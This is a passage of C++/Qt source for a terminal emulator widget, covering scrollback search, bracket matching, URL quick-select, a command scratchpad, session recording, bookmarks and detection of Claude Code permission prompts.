        effectivePattern = QStringLiteral("\\b(?:") + effectivePattern + QStringLiteral(")\\b");
    }
    // ANTS-1665 — a catastrophic regex typed into the search box (e.g.
    // `(a+)+$`) would otherwise backtrack the PCRE2 engine on every scrollback
    // line and freeze the GUI. Prefix PCRE2's LIMIT_MATCH so a slow match
    // aborts in milliseconds (surfaced as 0 matches) instead of hanging.
    effectivePattern = ants::regex::hardenUserRegex(effectivePattern);

    QRegularExpression::PatternOptions opts =
        QRegularExpression::UseUnicodePropertiesOption;
    if (!m_searchCaseSensitive) {
        opts |= QRegularExpression::CaseInsensitiveOption;
    }

    QRegularExpression re(effectivePattern, opts);
    if (!re.isValid()) {
        m_searchPatternInvalid = true;
        m_searchLabel->setText("!/!");
        m_searchLabel->setToolTip(re.errorString());
        applyInputStyle(true);
        update();
        return;
    }
    m_searchLabel->setToolTip(QString());
    applyInputStyle(false);

    m_searchRe = re;
    m_searchScanNext = m_grid->scrollbackSize() + m_grid->rows() - 1;
    m_searchPickPending = true;
    continueSearchScan();
}

void TerminalWidget::continueSearchScan() {
    if (!m_searchRe) return;
    const QRegularExpression &re = *m_searchRe;
    // Output between slices can shrink the grid; never read past its end.
    const int totalLines = m_grid->scrollbackSize() + m_grid->rows();
    m_searchScanNext = std::min(m_searchScanNext, totalLines - 1);

    // ANTS-6494 — scan newest first and stop at the cap, so a capped search
    // keeps the matches nearest the screen. Each slice's lines are all older
    // than the matches already kept, so the slice, put in line order, goes
    // in front of them.
    const int sliceLines = std::max(1, m_searchSliceCells / std::max(1, m_grid->cols()));
    const int sliceEnd = std::max(-1, m_searchScanNext - sliceLines);
    std::vector<SearchMatch> slice;
    int gl = m_searchScanNext;
    for (; gl > sliceEnd && m_searchMatches.size() + slice.size() < kMaxSearchMatches; --gl)
        appendLineMatches(re, gl, slice);
    std::sort(slice.begin(), slice.end(), [](const SearchMatch &a, const SearchMatch &b) {
        return a.globalLine != b.globalLine ? a.globalLine < b.globalLine : a.col < b.col;
    });
    m_searchMatches.insert(m_searchMatches.begin(), slice.begin(), slice.end());
    if (m_currentMatchIdx >= 0) m_currentMatchIdx += static_cast<int>(slice.size());
    m_searchScanNext = gl;
    if (m_searchMatches.size() >= kMaxSearchMatches) {
        if (gl >= 0) m_searchMatchesCapped = true;
        m_searchScanNext = -1;
    }
    capSearchMatches();

    pickPendingCurrentMatch();
    updateSearchCounter();
    update();
    if (m_searchScanNext >= 0) m_searchScanTimer.start();
}

void TerminalWidget::pickPendingCurrentMatch() {
    if (!m_searchPickPending) return;
    const auto view = currentView();
    const int viewCenter = view.lineAt(std::min(view.count() - 1, m_grid->rows() / 2));
    const bool done = m_searchScanNext < 0;
    // A line at or below the centre not yet scanned could hold the match.
    if (!done && m_searchScanNext >= viewCenter) return;
    const auto at = std::lower_bound(
        m_searchMatches.begin(), m_searchMatches.end(), viewCenter,
        [](const SearchMatch &m, int line) { return m.globalLine < line; });
    if (at != m_searchMatches.end()) {
        m_currentMatchIdx = static_cast<int>(at - m_searchMatches.begin());
    } else if (!done) {
        return;  // none below the centre: the oldest match wins, once known
    } else if (!m_searchMatches.empty()) {
        m_currentMatchIdx = 0;
    }
    m_searchPickPending = false;
    scrollToMatch();
}

void TerminalWidget::updateSearchCounter() {
    QString total = QString::number(m_searchMatches.size());
    if (m_searchMatchesCapped) total += QLatin1Char('+');
    // ANTS-5418 — the total is still growing while the scan runs.
    if (m_searchScanNext >= 0) total += QChar(0x2026);  // …
    m_searchLabel->setText(QString("%1/%2")
        .arg(m_searchMatches.empty() ? 0 : m_currentMatchIdx + 1)
        .arg(total));
}

void TerminalWidget::capSearchMatches() {
    if (m_searchMatches.size() <= kMaxSearchMatches) return;
    const auto excess =
        static_cast<std::ptrdiff_t>(m_searchMatches.size() - kMaxSearchMatches);
    m_searchMatches.erase(m_searchMatches.begin(), m_searchMatches.begin() + excess);
    m_searchMatchesCapped = true;
    if (m_currentMatchIdx >= 0)
        m_currentMatchIdx = static_cast<int>(
            std::max<std::ptrdiff_t>(0, m_currentMatchIdx - excess));
}

void TerminalWidget::shiftSearchMatches(int dropped) {
    // Matches are in ascending line order, so the dropped ones lead.
    const auto firstKept = std::find_if(
        m_searchMatches.begin(), m_searchMatches.end(),
        [dropped](const SearchMatch &m) { return m.globalLine >= dropped; });
    const int gone = static_cast<int>(firstKept - m_searchMatches.begin());
    m_searchMatches.erase(m_searchMatches.begin(), firstKept);
    for (SearchMatch &m : m_searchMatches) m.globalLine -= dropped;
    // A scan still running moves with its lines; one whose lines are all
    // gone is done, and its queued slice finishes it.
    if (m_searchScanNext >= 0) m_searchScanNext = std::max(-1, m_searchScanNext - dropped);
    if (m_searchMatches.empty())
        m_currentMatchIdx = -1;
    else if (m_currentMatchIdx >= 0)
        m_currentMatchIdx = std::max(0, m_currentMatchIdx - gone);
    updateSearchCounter();
}

void TerminalWidget::rescanSearchFrom(int firstLine) {
    if (!m_searchRe) return;
    const QRegularExpression &re = *m_searchRe;
    const int totalLines = m_grid->scrollbackSize() + m_grid->rows();
    firstLine = std::clamp(firstLine, 0, totalLines);
    std::optional<SearchMatch> current;
    if (m_currentMatchIdx >= 0) current = m_searchMatches[m_currentMatchIdx];
    m_searchMatches.erase(
        std::lower_bound(m_searchMatches.begin(), m_searchMatches.end(), firstLine,
                         [](const SearchMatch &m, int line) { return m.globalLine < line; }),
        m_searchMatches.end());
    // ANTS-5418 — a running scan has not reached the lines above its next
    // one; those this rescan covers are scanned here, and the scan resumes
    // above them.
    if (m_searchScanNext >= firstLine) m_searchScanNext = firstLine - 1;
    // ANTS-6494 — trimming at twice the cap keeps memory bounded while the
    // erase from the front stays rare.
    for (int gl = firstLine; gl < totalLines; ++gl) {
        appendLineMatches(re, gl, m_searchMatches);
        if (m_searchMatches.size() >= 2 * kMaxSearchMatches) capSearchMatches();
    }
    capSearchMatches();

    // The same match stays current; if output rewrote it, the next one after
    // it does. With no current match the first match becomes current, unless
    // a running scan has yet to choose one.
    m_currentMatchIdx = -1;
    if (!m_searchMatches.empty() && (current || !m_searchPickPending)) {
        m_currentMatchIdx = 0;
        if (current) {
            const auto at = std::lower_bound(
                m_searchMatches.begin(), m_searchMatches.end(), *current,
                [](const SearchMatch &a, const SearchMatch &b) {
                    return a.globalLine != b.globalLine ? a.globalLine < b.globalLine
                                                        : a.col < b.col;
                });
            m_currentMatchIdx = static_cast<int>(
                std::min<std::ptrdiff_t>(at - m_searchMatches.begin(),
                                         static_cast<std::ptrdiff_t>(m_searchMatches.size()) - 1));
        }
    }
    updateSearchCounter();
}

void TerminalWidget::scrollToMatch() {
    if (m_currentMatchIdx < 0) return;
    const auto &m = m_searchMatches[m_currentMatchIdx];
    revealLine(m.globalLine);
    const auto view = currentView();
    if (view.rowOf(m.globalLine) < 0) {
        const int top = view.positionOf(m.globalLine) - m_grid->rows() / 2;
        scrollToGlobalLine(view.globalLine(std::max(0, top)));
    }
}

void TerminalWidget::searchNext() {
    if (m_searchMatches.empty()) return;
    m_searchPickPending = false;  // the user's choice outranks the scan's
    m_currentMatchIdx = (m_currentMatchIdx + 1) % static_cast<int>(m_searchMatches.size());
    scrollToMatch();
    updateSearchCounter();
    update();
}

void TerminalWidget::searchPrev() {
    if (m_searchMatches.empty()) return;
    m_searchPickPending = false;  // the user's choice outranks the scan's
    m_currentMatchIdx = (m_currentMatchIdx - 1 + static_cast<int>(m_searchMatches.size()))
                        % static_cast<int>(m_searchMatches.size());
    scrollToMatch();
    updateSearchCounter();
    update();
}

bool TerminalWidget::isCellCurrentMatch(int globalLine, int col) const {
    if (m_currentMatchIdx < 0 || m_currentMatchIdx >= static_cast<int>(m_searchMatches.size()))
        return false;
    const auto &m = m_searchMatches[m_currentMatchIdx];
    return m.globalLine == globalLine && col >= m.col && col < m.col + m.length;
}

// --- Bracket Matching ---

uint32_t TerminalWidget::getCellCodepoint(int globalLine, int col) const {
    return cellAtGlobal(globalLine, col).codepoint;
}

TerminalWidget::BracketPair TerminalWidget::findMatchingBracket() const {
    int cursorRow = m_grid->cursorRow();
    int cursorCol = m_grid->cursorCol();

    // Return cached result if cursor hasn't moved and the content under it
    // hasn't changed. paintEvent calls this before invalidateSpanCaches, so
    // m_spanCacheDirty still says whether output landed since the last
    // paint; a scrollback push moves every global line even when the
    // cursor's screen cell stays put.
    const uint64_t pushed = m_grid->scrollbackPushed();
    if (!m_spanCacheDirty && pushed == m_cachedBracketPushed &&
        cursorRow == m_cachedBracketCursorRow && cursorCol == m_cachedBracketCursorCol)
        return m_cachedBracket;
    m_cachedBracketCursorRow = cursorRow;
    m_cachedBracketCursorCol = cursorCol;
    m_cachedBracketPushed = pushed;

    int scrollbackSize = m_grid->scrollbackSize();
    int cursorGL = scrollbackSize + cursorRow;

    uint32_t ch = getCellCodepoint(cursorGL, cursorCol);

    static constexpr char32_t openBrackets[]  = {'(', '[', '{'};
    static constexpr char32_t closeBrackets[] = {')', ']', '}'};

    auto cacheAndReturn = [this](BracketPair bp) {
        m_cachedBracket = bp;
        return bp;
    };

    // ANTS-1815 — bound the scan window. An off-screen match can never be
    // highlighted, but an unmatched open/close bracket at the cursor with a
    // deep (up to 1M-line) scrollback would otherwise walk the entire buffer
    // on the GUI thread inside paintEvent — a multi-hundred-ms paint stall.
    // A few screens past the viewport is more than enough for a visible match.
    const int scanSpan = std::max(64, m_grid->rows() * 8);

    for (int i = 0; i < 3; ++i) {
        if (ch == openBrackets[i]) {
            int depth = 1;
            int gl = cursorGL, col = cursorCol + 1;
            int totalLines = scrollbackSize + m_grid->rows();
            const int maxGl = cursorGL + scanSpan;
            int cols = m_grid->cols();
            while (gl < totalLines && gl <= maxGl && depth > 0) {
                if (col >= cols) { col = 0; ++gl; continue; }
                uint32_t c = getCellCodepoint(gl, col);
                if (c == openBrackets[i]) ++depth;
                else if (c == closeBrackets[i]) --depth;
                if (depth == 0) return cacheAndReturn({cursorGL, cursorCol, gl, col});
                ++col;
            }
            return cacheAndReturn({-1, -1, -1, -1});
        }
    }

    for (int i = 0; i < 3; ++i) {
        if (ch == closeBrackets[i]) {
            int depth = 1;
            int gl = cursorGL, col = cursorCol - 1;
            const int minGl = cursorGL - scanSpan;
            int cols = m_grid->cols();
            while (gl >= 0 && gl >= minGl && depth > 0) {
                if (col < 0) { --gl; col = cols - 1; continue; }
                uint32_t c = getCellCodepoint(gl, col);
                if (c == closeBrackets[i]) ++depth;
                else if (c == openBrackets[i]) --depth;
                if (depth == 0) return cacheAndReturn({gl, col, cursorGL, cursorCol});
                --col;
            }
            return cacheAndReturn({-1, -1, -1, -1});
        }
    }

    return cacheAndReturn({-1, -1, -1, -1});
}

// --- URL Quick-Select Mode ---

void TerminalWidget::enterUrlQuickSelect() {
    m_urlQuickSelectActive = true;
    m_quickSelectInput.clear();
    m_quickSelectLabels.clear();

    const auto view = currentView();
    // Collect all URLs visible on screen
    int labelIdx = 0;
    QString labels = "asdfghjklqwertyuiopzxcvbnm";

    // Extended patterns: git SHAs, IP addresses, email addresses
    static QRegularExpression rxSha("\\b[0-9a-f]{7,40}\\b");
    static QRegularExpression rxIp("\\b(?:\\d{1,3}\\.){3}\\d{1,3}(?::\\d+)?\\b");
    static QRegularExpression rxEmail("\\b[\\w.+-]+@[\\w.-]+\\.[a-zA-Z]{2,}\\b");

    for (int row = 0; row < view.count() && labelIdx < labels.size(); ++row) {
        const int gl = view.lineAt(row);
        // First: URLs and file paths (from existing detection)
        const auto &spans = urlSpansForLine(gl);
        for (const auto &s : spans) {
            if (labelIdx >= labels.size()) break;
            QuickSelectLabel ql;
            ql.globalLine = gl;
            ql.startCol = s.startCol;
            ql.endCol = s.endCol;
            ql.matchText = s.url;
            ql.isFilePath = s.isFilePath;
            ql.isOsc8 = s.isOsc8;
            ql.visible = s.visible;
            ql.isLink = true;
            ql.label = labels.mid(labelIdx, 1);
            m_quickSelectLabels.push_back(ql);
            ++labelIdx;
        }

        // Then: extended patterns (SHAs, IPs, emails)
        if (labelIdx >= labels.size()) break;
        QString lt = lineText(gl);
        std::optional<LineColumns> ltCols;   // offsets → cells, on first match

        auto addMatches = [&](const QRegularExpression &rx) {
            auto it = rx.globalMatch(lt);
            while (it.hasNext() && labelIdx < labels.size()) {
                auto m = it.next();
                if (!ltCols) ltCols = lineColumns(gl);
                int sc = ltCols->columnAt(m.capturedStart());
                int ec = ltCols->lastColumnBefore(m.capturedEnd());
                // Skip if overlapping with an existing URL span
                bool overlaps = false;
                for (const auto &existing : m_quickSelectLabels) {
                    if (existing.globalLine == gl && sc <= existing.endCol && ec >= existing.startCol) {
                        overlaps = true;
                        break;
                    }
                }
                if (overlaps) continue;

                QuickSelectLabel ql;
                ql.globalLine = gl;
                ql.startCol = sc;
                ql.endCol = ec;
                ql.matchText = m.captured();
                ql.label = labels.mid(labelIdx, 1);
                m_quickSelectLabels.push_back(ql);
                ++labelIdx;
            }
        };

        addMatches(rxSha);
        addMatches(rxIp);
        addMatches(rxEmail);
    }

    if (m_quickSelectLabels.empty()) {
        m_urlQuickSelectActive = false;
        return;
    }

    update();
}

void TerminalWidget::exitUrlQuickSelect() {
    m_urlQuickSelectActive = false;
    m_quickSelectInput.clear();
    m_quickSelectLabels.clear();
    update();
}

// --- Command Output Folding ---

void TerminalWidget::toggleFoldAtCursor() {
    int globalLine = m_grid->scrollbackSize() + m_grid->cursorRow();
    std::vector<PromptRegion> &regions = m_grid->promptRegions();
    // Newest first: the block the cursor is in, else the nearest above it.
    for (size_t i = regions.size(); i-- > 0;) {
        if (globalLine >= regions[i].startLine && canFold(regions, i)) {
            toggleFoldAt(static_cast<int>(i));
            return;
        }
    }
}

// --- Badge Text ---

void TerminalWidget::setBadgeText(const QString &text) {
    m_badgeText = text;
    update();
}

// --- Scratchpad (Multi-line Command Editor) ---

void TerminalWidget::showScratchpad() {
    if (m_scratchpad) {
        m_scratchpad->show();
        m_scratchpad->findChild<QPlainTextEdit *>()->setFocus();
        return;
    }

    m_scratchpad = new QWidget(this);
    m_scratchpad->setObjectName("scratchpad");

    auto *layout = new QVBoxLayout(m_scratchpad);
    layout->setContentsMargins(12, 8, 12, 8);
    layout->setSpacing(6);

    auto *titleLabel = new QLabel("Scratchpad — compose multi-line command", m_scratchpad);
    titleLabel->setStyleSheet("color: gray; font-size: 11px;");
    layout->addWidget(titleLabel);

    auto *edit = new QPlainTextEdit(m_scratchpad);
    edit->setObjectName("scratchpadEdit");
    edit->setPlaceholderText("Type your command here...\nCtrl+Enter to send, Escape to close");
    edit->setMinimumHeight(100);
    edit->setFont(m_font);
    layout->addWidget(edit);

    auto *btnLayout = new QHBoxLayout();
    btnLayout->addStretch();
    auto *sendBtn = new QPushButton("Send (Ctrl+Enter)", m_scratchpad);
    auto *closeBtn = new QPushButton("Close (Esc)", m_scratchpad);
    btnLayout->addWidget(sendBtn);
    btnLayout->addWidget(closeBtn);
    layout->addLayout(btnLayout);

    // Style
    m_scratchpad->setStyleSheet(
        "QWidget#scratchpad { background: rgba(30,30,50,230); border: 1px solid rgba(100,100,140,150); border-radius: 8px; }"
        "QPlainTextEdit { background: rgba(20,20,35,200); color: #CDD6F4; border: 1px solid rgba(80,80,110,120); border-radius: 4px; padding: 6px; }"
        "QPushButton { background: rgba(60,60,90,200); color: #CDD6F4; border: 1px solid rgba(100,100,140,150); border-radius: 4px; padding: 4px 12px; }"
        "QPushButton:hover { background: rgba(80,80,120,220); }"
    );

    connect(sendBtn, &QPushButton::clicked, this, &TerminalWidget::sendScratchpad);

    connect(closeBtn, &QPushButton::clicked, this, &TerminalWidget::hideScratchpad);

    // Ctrl+Enter to send, Escape to close. The edit child holds focus while the
    // scratchpad is visible, so its key events never reach TerminalWidget's
    // event() override — they must be intercepted via eventFilter() instead.
    // ANTS-1656 (pre-fix this installed the filter but no eventFilter() existed,
    // so QPlainTextEdit swallowed Ctrl+Enter as a newline and the shortcut was
    // dead).
    edit->installEventFilter(this);

    placeOverlays();
    m_scratchpad->show();
    edit->setFocus();
}

void TerminalWidget::hideScratchpad() {
    if (m_scratchpad) {
        m_scratchpad->hide();
        setFocus();
    }
}

void TerminalWidget::sendScratchpad() {
    if (!m_scratchpad) return;
    auto *edit = m_scratchpad->findChild<QPlainTextEdit *>();
    if (!edit) return;
    QString text = edit->toPlainText();
    if (text.isEmpty()) {
        hideScratchpad();
        return;
    }
    if (hasPty()) {
        // ANTS-4456 — the Enter must ride WITH the paste, not follow this
        // call. pasteToTerminal returns immediately when the payload trips
        // the confirmation dialog, so writing \r here sent a bare Enter to
        // the shell first — executing whatever sat on the command line —
        // and then delivered the scratchpad text with no Enter at all. On
        // Cancel the Enter had already gone. A newline is itself a risk
        // reason, so this was the scratchpad's normal path.
        // The text goes only once it is sent: a cancelled confirmation leaves
        // it in the pad.
        pasteToTerminal(text.toUtf8(), /*submitAfter=*/true,
                        [pad = QPointer<QPlainTextEdit>(edit)] { if (pad) pad->clear(); });
    }
    hideScratchpad();
}

bool TerminalWidget::eventFilter(QObject *obj, QEvent *ev) {
    // ANTS-1656 — the scratchpad's QPlainTextEdit holds focus while visible, so
    // its Ctrl+Enter (send) / Escape (close) shortcuts are intercepted here
    // rather than in event(), which only sees events delivered to the widget
    // itself. Without this, QPlainTextEdit swallows Ctrl+Enter as a newline.
    if (m_scratchpad && ev->type() == QEvent::KeyPress &&
        obj == m_scratchpad->findChild<QPlainTextEdit *>()) {
        if (handleScratchpadKey(static_cast<QKeyEvent *>(ev)))
            return true;
    }
    return QWidget::eventFilter(obj, ev);
}

// The scratchpad's shortcuts: Escape closes it, Ctrl+Enter sends it.
bool TerminalWidget::handleScratchpadKey(QKeyEvent *ke) {
    if (ke->key() == Qt::Key_Escape) {
        hideScratchpad();
        return true;
    }
    if ((ke->key() == Qt::Key_Return || ke->key() == Qt::Key_Enter) &&
        (ke->modifiers() & Qt::ControlModifier)) {
        sendScratchpad();
        return true;
    }
    return false;
}

// --- Terminal Recording (asciicast v2) ---

void TerminalWidget::startRecording(const QString &path) {
    if (m_recording) return;
    m_recordFile = std::make_unique<QFile>(path);
    if (!m_recordFile->open(QIODevice::WriteOnly | QIODevice::Truncate)) {
        const QString reason = m_recordFile->errorString();
        m_recordFile.reset();
        emit captureFailed(tr("Not recording: could not open %1 (%2)").arg(path, reason));
        return;
    }
    // ANTS-4456 — the cast carries the same byte stream as the session log.
    // Applied here rather than at the caller so any future caller inherits it.
    if (!setOwnerOnlyPerms(*m_recordFile)) {
        // ANTS-5151 — a recording that cannot be made private is not made,
        // and the user is told.
        qWarning("Could not set owner-only permissions on recording %s — not "
                 "recording", qPrintable(path));
        m_recordFile->close();
        QFile::remove(path);
        m_recordFile.reset();
        emit captureFailed(tr("Not recording: could not make %1 private").arg(path));
        return;
    }

    // Write asciicast v2 header
    QString header = QString(R"({"version": 2, "width": %1, "height": %2, "timestamp": %3, "env": {"TERM": "xterm-256color"}})")
        .arg(m_grid->cols())
        .arg(m_grid->rows())
        .arg(QDateTime::currentSecsSinceEpoch());
    // ANTS-6654 — a cast with no header is no cast: a failed write (a full
    // disk) stops here and says so.
    const QByteArray headerLine = header.toUtf8() + "\n";
    if (m_recordFile->write(headerLine) != headerLine.size() || !m_recordFile->flush()) {
        m_recordFile->close();
        QFile::remove(path);
        m_recordFile.reset();
        emit captureFailed(tr("Not recording: could not write %1").arg(path));
        return;
    }

    m_recordTimer.start();
    m_recordDecoder = QStringDecoder(QStringDecoder::Utf8);  // ANTS-5078
    m_recording = true;
}

void TerminalWidget::stopRecording() {
    if (!m_recording) return;
    m_recording = false;
    if (!m_recordFile) return;
    // A write can also fail when the buffer goes to disk.
    const bool whole = m_recordFile->error() == QFileDevice::NoError && m_recordFile->flush();
    const QString path = m_recordFile->fileName();
    m_recordFile->close();
    m_recordFile.reset();
    if (!whole)
        emit captureFailed(tr("Recording stopped: could not write all of %1").arg(path));
}

// --- Bookmarks ---

// ANTS-5686 — search matches and bookmarks are global lines, so they move
// with their lines; those on a dropped line go (ANTS-6654 for bookmarks).
void TerminalWidget::dropFrontLines(qint64 dropped) {
    if (dropped <= 0) return;
    if (!m_searchMatches.empty() || m_searchScanNext >= 0)
        shiftSearchMatches(static_cast<int>(
            std::min<qint64>(dropped, std::numeric_limits<int>::max())));
    if (!m_bookmarks.empty()) {
        std::erase_if(m_bookmarks, [&](int bm) { return bm < dropped; });
        for (int &bm : m_bookmarks) bm -= static_cast<int>(dropped);
    }
    if (m_hasSelection || m_selecting) {
        if (std::max(m_selStart.line, m_selEnd.line) < dropped && !m_selecting) {
            clearSelection();
        } else {
            // The part whose lines are gone is cut off.
            for (CellPos *pos : {&m_selStart, &m_selEnd}) {
                if (pos->line < dropped)
                    *pos = CellPos{0, m_rectSelection ? pos->col : 0};
                else
                    pos->line -= static_cast<int>(dropped);
            }
        }
    }
}

// ANTS-7039 — acts on the grid, as CSI 3J from a program does. Writing CSI 3J
// to the PTY sent it to the shell as typed input.
void TerminalWidget::clearScrollback() {
    const int dropped = m_grid->scrollbackSize();
    m_grid->clearScrollback();
    dropFrontLines(dropped);
    clearSelection();
    goToBottom();
    update();
}

void TerminalWidget::toggleBookmark() {
    int globalLine = m_grid->scrollbackSize() + m_grid->cursorRow();
    auto it = std::find(m_bookmarks.begin(), m_bookmarks.end(), globalLine);
    if (it != m_bookmarks.end()) {
        m_bookmarks.erase(it);
    } else {
        m_bookmarks.push_back(globalLine);
        std::sort(m_bookmarks.begin(), m_bookmarks.end());
    }
    update();
}

void TerminalWidget::nextBookmark() {
    if (m_bookmarks.empty()) return;
    const int viewTop = firstVisibleGlobalLine();
    for (int bm : m_bookmarks) {
        if (bm > viewTop + 1) {  // one-line margin: see navigatePrompt
            revealLine(bm);
            scrollToGlobalLine(bm);
            return;
        }
    }
    revealLine(m_bookmarks.front());
    scrollToGlobalLine(m_bookmarks.front());  // wrap to the first
}

void TerminalWidget::prevBookmark() {
    if (m_bookmarks.empty()) return;
    const int viewTop = firstVisibleGlobalLine();
    for (int i = static_cast<int>(m_bookmarks.size()) - 1; i >= 0; --i) {
        if (m_bookmarks[i] < viewTop - 1) {  // one-line margin: see navigatePrompt
            revealLine(m_bookmarks[i]);
            scrollToGlobalLine(m_bookmarks[i]);
            return;
        }
    }
    revealLine(m_bookmarks.back());
    scrollToGlobalLine(m_bookmarks.back());  // wrap to the last
}

void TerminalWidget::setPadding(int px) {
    m_padding = qBound(0, px, 32);
    recalcGridSize();
    update();
}

void TerminalWidget::updateScrollToBottomButton() {
    if (!m_scrollToBottomBtn) return;
    const bool transcript = claudeTranscriptShown();
    if (m_scrollOffset > 0 || transcript) {
        m_scrollToBottomBtn->setToolTip(transcript ? "Leave the transcript" : "Scroll to bottom");
        int x = width() - 52;
        int y = height() - 52;
        m_scrollToBottomBtn->move(x, y);
        m_scrollToBottomBtn->show();
        m_scrollToBottomBtn->raise();
        // ANTS-1330 — the prompt-jump chips stack above the back-to-bottom
        // chip, reusing its x/y. Shown only in Claude Code's transcript view, or
        // when scrolled up AND at least one OSC 133 prompt has been recorded:
        // without shell integration they would be inert, but for prompts typed
        // to a classic Claude Code. Finding those here would scan the scrollback
        // on every batch.
        if (m_promptPrevBtn && m_promptNextBtn) {
            if (transcript || !m_grid->promptRegions().empty()) {
                m_promptNextBtn->move(x, y - 40);
                m_promptNextBtn->show();
                m_promptNextBtn->raise();
                m_promptPrevBtn->move(x, y - 80);
                m_promptPrevBtn->show();
                m_promptPrevBtn->raise();
            } else {
                m_promptNextBtn->hide();
                m_promptPrevBtn->hide();
            }
        }
    } else {
        m_scrollToBottomBtn->hide();
        if (m_promptNextBtn) m_promptNextBtn->hide();
        if (m_promptPrevBtn) m_promptPrevBtn->hide();
    }
}

void TerminalWidget::setBackgroundOpacity(double opacity) {
    m_backgroundOpacity = qBound(0.0, opacity, 1.0);
    update();
}

// --- Recent output for AI context ---

QString TerminalWidget::recentOutput(int lines) const {
    QStringList result;
    int scrollbackSize = m_grid->scrollbackSize();
    int totalLines = scrollbackSize + m_grid->rows();

    int start = std::max(0, totalLines - lines);
    for (int i = start; i < totalLines; ++i) {
        result.append(lineText(i));
    }
    return result.join('\n');
}

// ANTS-5061 — one line per LOGICAL line: a row the grid soft-wrapped is
// joined to the row after it. The window is recentOutput's last `lines`
// rows, widened backwards to the start of the line it opens in.
QString TerminalWidget::recentLogicalOutput(int lines) const {
    if (lines <= 0) return {};
    constexpr int kMaxBackRows = 1000;  // bound the widening on a huge line
    const int totalLines = m_grid->scrollbackSize() + m_grid->rows();

    int start = std::max(0, totalLines - lines);
    for (int back = 0; start > 0 && back < kMaxBackRows && rowWrapped(start - 1); ++back)
        --start;

    QStringList result;
    QString current;
    for (int i = start; i < totalLines; ++i) {
        current += lineText(i);
        if (!rowWrapped(i) || i == totalLines - 1) {
            result.append(current);
            current.clear();
        }
    }
    return result.join('\n');
}

// --- Shell CWD ---

QString TerminalWidget::shellCwd() const {
    pid_t pid = ptyChildPid();
    if (pid <= 0) return {};
    QFileInfo cwdInfo(QString("/proc/%1/cwd").arg(pid));
    return cwdInfo.exists() ? cwdInfo.symLinkTarget() : QString();
}

pid_t TerminalWidget::shellPid() const {
    return ptyChildPid();
}

// --- Claude Code permission detection ---

void TerminalWidget::checkForClaudePermissionPrompt() {
    // ANTS-1858 — AskUserQuestion / pure-selection prompt detection.
    // Claude blocks on the user just like a tool-permission prompt, but
    // it is auto-allowed (no PermissionRequest hook) and renders a
    // different footer: "Enter to select · ↑/↓ to navigate · Esc to
    // cancel". The tool-permission scan below anchors on "Tab to
    // accept" / "Do you want to proceed", so without this branch the
    // tab dot never leaves Idle (grey) during a question. Emit a
    // rule-less signal so mainwindow lights the "awaiting input" dot +
    // "Claude: prompting" label WITHOUT an allow/deny/allowlist button
    // (a question has no rule). "Enter to select" is the ASCII-stable
    // anchor; a genuine permission prompt (which wins) is excluded so a
    // future Claude Code that renders both strings doesn't double-fire.
    //
    // Both detectors and the structure check read the last this-many lines.
    static constexpr int kLookbackLines = 12;
    {
        const int total = m_grid->scrollbackSize() + m_grid->rows();
        bool questionFooter = false;
        bool permFooter = false;
        for (int i = total - 1; i >= std::max(0, total - kLookbackLines); --i) {
            const QString text = lineText(i);
            if (ClaudePromptDetect::containsPermissionAnchor(text))
                permFooter = true;
            if (ClaudePromptDetect::containsQuestionAnchor(text))
                questionFooter = true;
        }
        const bool questionVisible = questionFooter && !permFooter;
        if (questionVisible) {
            m_claudeQuestionMissedCount = 0;
            m_claudeQuestionHookHeld = false;  // ANTS-7917 — the screen shows it
            if (!m_claudeQuestionActive) {
                m_claudeQuestionActive = true;
                emit claudeQuestionDetected();
            }
        } else if (m_claudeQuestionActive && !m_claudeQuestionHookHeld) {
            // Same debounce as the permission footer below.
            if (++m_claudeQuestionMissedCount >= kMissedScansToRetract) {
                m_claudeQuestionActive = false;
                m_claudeQuestionMissedCount = 0;
                emit claudeQuestionCleared();
            }
        }
    }

    // Claude Code permission prompts have this structure:
    //   <Tool header>          e.g. "Bash command", "Read", "Edit", etc.
    //   <command/path details>
    //   ...
    //   y · yes / n · no
    //   Esc to cancel · Tab to accept · Ctrl+e to explain
    //
    // Strategy: anchor on the distinctive footer, then scan backwards for the tool header.

    int scrollbackSize = m_grid->scrollbackSize();
    int totalLines = scrollbackSize + m_grid->rows();
    // The tool header sits above the command's details, so its search (Step 2)
    // reaches further back than kLookbackLines.
    constexpr int kHeaderLookbackLines = 30;
    int scanStart = std::max(0, totalLines - kHeaderLookbackLines);

    // Step 1: Find the Claude Code prompt footer: a line holding one of
    // ClaudePromptDetect::containsPermissionAnchor's phrases ("Tab to
    // accept", "Do you want to proceed", ...).
    //
    // ANTS-1993 — gate the whole scan on a structural check first. A
    // genuine prompt is a multi-line widget (anchor + selection UI); a
    // single hostile line containing one weak anchor ("always allow",
    // "allow access to") must NOT manufacture a phantom allowlist button
    // pre-filled with an attacker-chosen rule. When the structure is
    // absent, footerLine stays -1 and the no-prompt debounce below
    // retracts any stale rule, exactly as if no footer were on screen.
    QStringList claudeRecentLines;
    claudeRecentLines.reserve(kLookbackLines);
    for (int i = std::max(0, totalLines - kLookbackLines); i < totalLines; ++i)
        claudeRecentLines << lineText(i);
    const bool claudePromptStructure =
        ClaudePromptDetect::isPermissionPromptStructure(claudeRecentLines);

    int footerLine = -1;
    if (claudePromptStructure) {
        for (int i = totalLines - 1; i >= std::max(0, totalLines - kLookbackLines); --i) {
            if (ClaudePromptDetect::containsPermissionAnchor(lineText(i))) {
                footerLine = i;
                break;
            }
        }
    }
    if (footerLine < 0) {
        // No prompt on screen this scan. Debounce: require
        // kMissedScansToRetract consecutive misses before retracting, so a
        // transient TUI repaint that briefly pushes the footer out of the
        // kLookbackLines window doesn't nuke the "Add to allowlist" button
        // while the prompt is still live. The user-visible retraction
        // latency on a real approve/decline is at most 3 * 300 ms
        // ≈ 900 ms, which stays under the "did it work?" threshold.
        if (!m_lastDetectedRule.isEmpty()) {
            if (++m_claudePermissionMissedCount >= kMissedScansToRetract) {
                m_lastDetectedRule.clear();
                m_claudePermissionMissedCount = 0;
                emit claudePermissionCleared();
            }
        } else {
            m_claudePermissionMissedCount = 0;
        }
        return;
    }
    // Footer found → reset miss counter so the next genuine dismiss
    // gets the full N-scan debounce.
    m_claudePermissionMissedCount = 0;

    // Step 2: Scan backwards from footer for the tool type header
    static QRegularExpression bashRe(R"(Bash\s+command|Bash\()");
    static QRegularExpression otherToolRe(
        R"(\b(Read|Edit|Write|Glob|Grep|WebFetch|WebSearch|Agent|NotebookEdit|Bash|TaskCreate|TaskUpdate|Skill|ToolSearch)\b)");
    // Also match "allow access to <path>" patterns from newer prompts
    static QRegularExpression allowAccessRe(R"(allow\s+access\s+to\s+(.+?)(?:\s+from|\s*$))");

    QString toolType;
